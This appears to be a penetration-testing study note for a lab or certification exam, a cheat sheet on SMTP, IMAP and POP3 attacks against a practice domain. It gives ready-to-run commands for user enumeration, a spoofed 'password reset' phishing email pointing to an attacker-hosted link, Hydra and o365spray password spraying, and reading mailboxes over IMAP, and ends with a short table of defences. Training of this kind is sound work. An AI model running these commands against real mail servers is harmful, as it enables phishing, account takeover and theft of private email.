# 03 — SMTP Enumeration & Attacks
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

> [!TLDR]
> **WHEN:** Port 25 (SMTP), 465/587 (Submission), or 110/143/993/995 (IMAP/POP3) is open.
>
> **FLOW:** MX LOOKUP → USER ENUM (VRFY/RCPT) → RELAY TEST → CREDENTIAL SPRAY → EMAIL ACCESS
>
> **PRIMARY CHECKS:** `smtp-user-enum`, `swaks`, `hydra`, `o365spray`
>
> **GOAL:** Enumerate valid users, exploit open relays for phishing, and harvest credentials/flags from mailboxes.

---

## 🎯 OBJECTIVE

Identify valid email addresses for password spraying, abuse open relays to send spoofed emails, and access mailboxes via IMAP/POP3 to extract sensitive information or flags.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# MX Record Lookup (Find Mail Servers)
host -t mx inlanefreight.local
dig mx inlanefreight.local | grep "MX"

# Nmap Service & Script Scan
nmap -p 25,110,143,465,587,993,995 --script smtp-commands,smtp-enum-users,smtp-open-relay,smtp-ntlm-info 172.16.5.25 -oA mail_enum
```

## Manual

### Banner & Capabilities

```bash
nc -nv 172.16.5.25 25
EHLO test.com
# Look for: VRFY, EXPN, AUTH LOGIN, STARTTLS
```

> [!CHECK]  
> **Look for:**
> - `VRFY` / `EXPN` support (User enumeration).
> - `AUTH` mechanisms (LOGIN, PLAIN).
> - Internal domain names in NTLM responses.
> - Cloud vs. Custom server (e.g., `outlook.com` vs. `mail.corp.local`).

---

# 🧭 02 — DECISION TREE

```text
                     MAIL SERVER FOUND
                          │
                          ▼
                 Is it Cloud (O365/GSuite)?
                    │           │
                   YES          NO (On-Prem)
                    │           │
                    ▼           ▼
              o365spray      VRFY/EXPN Enabled?
              (Enum/Spray)        │
                                 YES          NO
                                  │           │
                                  ▼           ▼
                            smtp-user-enum   RCPT TO Enum
                            (VRFY/EXPN)      (smtp-user-enum)
                                  │           │
                                  ▼           ▼
                            Valid Users     Valid Users
                                  │           │
                                  ▼           ▼
                            Password Spray  Password Spray
                            (Hydra/o365)    (Hydra)
                                  │           │
                                  ▼           ▼
                            Access Mailbox  Access Mailbox
                            (IMAP/POP3)     (IMAP/POP3)
                                  │           │
                                  ▼           ▼
                            Extract Flags   Extract Flags
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — User Enumeration (VRFY/RCPT)

> [!WHEN]  
> Server supports `VRFY`, `EXPN`, or allows `RCPT TO` probing.

### CHECK

```bash
# Manual VRFY
nc -nv 172.16.5.25 25
EHLO test.com
VRFY root
# 250 = Valid, 550 = Invalid
```

### EXPLOIT

```bash
# Automated RCPT TO Enum (Most Reliable)
smtp-user-enum -M RCPT -U /usr/share/seclists/Usernames/metasploit/unix_users.txt -t 172.16.5.25 -D inlanefreight.local

# Nmap Script
nmap -p 25 --script smtp-enum-users --script-args smtp-enum-users.methods={VRFY,EXPN,RCPT} 172.16.5.25
```

### NEXT

Use valid usernames for **Password Spraying**.

---

## Attack Vector 2 — Open Relay Testing & Phishing

> [!WHEN]  
> Suspect the server forwards mail for any domain without auth.

### CHECK

```bash
nmap -p 25 --script smtp-open-relay 172.16.5.25
```

### EXPLOIT

```bash
# Send Phishing Email via Swaks
swaks --to victim@inlanefreight.local --from admin@inlanefreight.local --server 172.16.5.25 \
--header 'Subject: Urgent Password Reset' \
--body 'Click here: http://172.16.5.200/phish'
```

> [!WARNING]  
> Modern servers rarely allow open relay. If found, it’s a critical finding.

---

## Attack Vector 3 — Credential Spraying (On-Prem & Cloud)

> [!WHEN]  
> You have a list of valid users.

### CHECK

```bash
# On-Prem (POP3/IMAP/SMTP)
hydra -L users.txt -p 'Company123!' -f 172.16.5.25 pop3
hydra -L users.txt -p 'Company123!' -f 172.16.5.25 imap

# Office 365 (Cloud)
python3 o365spray.py --validate --domain inlanefreight.local
python3 o365spray.py --spray -U users.txt -p 'Spring2024!' --domain inlanefreight.local
```

> [!WARNING]  
> Use low thread counts (`-t 1` or `--count 1`) to avoid account lockouts.

---

## Attack Vector 4 — Mailbox Access (IMAP/POP3)

> [!WHEN]  
> Valid credentials obtained.

### EXPLOIT

```bash
# Manual IMAP Access
telnet 172.16.5.25 143
1 login "user@domain.com" "password"
2 select "INBOX"
3 FETCH 1 BODY[]
# Look for flags, passwords, or internal info in email body
```

### VERIFY

Check for emails containing "flag", "password", "config", or "admin".

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify valid user
smtp-user-enum -M RCPT -u admin -t 172.16.5.25 -D inlanefreight.local

# Verify mailbox access
curl -k imaps://172.16.5.25/INBOX -u user:pass
```

> [!SUCCESS]  
> You have extracted a flag or sensitive credential from an email.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Delete test emails if possible. Do not leave phishing links active.

### Action
- Remove sent items from the mailbox if you have write access.
- Clear local logs of sprayed credentials.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SMTP ATTACKS
│
├── MX Lookup → Find Server
├── User Enum → VRFY/RCPT/o365spray
├── Relay Test → Swaks (Phishing)
├── Password Spray → Hydra/o365spray
└── Mailbox Access → IMAP/POP3 → Get Flag
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|MX Lookup|`dig mx inlanefreight.local`|
|User Enum (RCPT)|`smtp-user-enum -M RCPT -U users.txt -t 172.16.5.25 -D <DOM>`|
|Open Relay|`nmap -p 25 --script smtp-open-relay 172.16.5.25`|
|Send Email|`swaks --to u@d --from a@evil --server 172.16.5.25`|
|Pop3 Spray|`hydra -L users.txt -p Pass123 -f 172.16.5.25 pop3`|
|O365 Spray|`o365spray.py --spray -U users.txt -p Pass123 --domain d`|
|IMAP Login|`telnet 172.16.5.25 143` → `1 login "u" "p"`|
|Fetch Email|`2 select "INBOX"` → `3 FETCH 1 BODY[]`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|User Enum|VRFY/RCPT logs|Disable VRFY/EXPN; Rate limit RCPT|
|Open Relay|Unauthenticated external mail|Restrict relay to authorized IPs|
|Password Spray|Failed login spikes|Account lockout; MFA|
|Phishing|Suspicious links|SPF/DKIM/DMARC; User Training|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Email is the identity layer of the enterprise.** Valid emails are keys to other services. Always check mailboxes for flags after cracking credentials.

> [!TLDR]  
> **1. Find MX → 2. Enum Users → 3. Spray Passwords → 4. Access IMAP → 5. Read Emails.**

---

Next: **04_SNMP**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

